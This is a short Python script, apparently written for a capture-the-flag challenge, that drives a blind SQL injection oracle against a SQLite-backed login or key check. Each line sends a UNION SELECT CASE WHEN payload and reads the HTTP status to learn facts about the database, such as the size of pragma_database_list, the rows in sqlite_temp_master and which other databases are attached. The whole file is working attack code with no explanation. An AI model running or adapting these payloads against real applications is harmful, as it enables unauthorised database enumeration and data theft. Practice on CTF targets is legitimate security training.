import sys,time
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
import sqli_blind as S
def o(c):
    st,b=S.raw_probe("' UNION SELECT CASE WHEN (%s) THEN 'mykey42' ELSE 'zzz' END -- " % c)
    time.sleep(1.0)
    return st==200
print("database_list count>1:", o("(SELECT count(*) FROM pragma_database_list)>1"), flush=True)
print("database_list count>2:", o("(SELECT count(*) FROM pragma_database_list)>2"), flush=True)
print("temp_master rows>0:", o("(SELECT count(*) FROM sqlite_temp_master)>0"), flush=True)
print("db list has temp:", o("EXISTS(SELECT 1 FROM pragma_database_list WHERE name='temp')"), flush=True)
print("db list has other:", o("EXISTS(SELECT 1 FROM pragma_database_list WHERE name NOT IN ('main','temp'))"), flush=True)
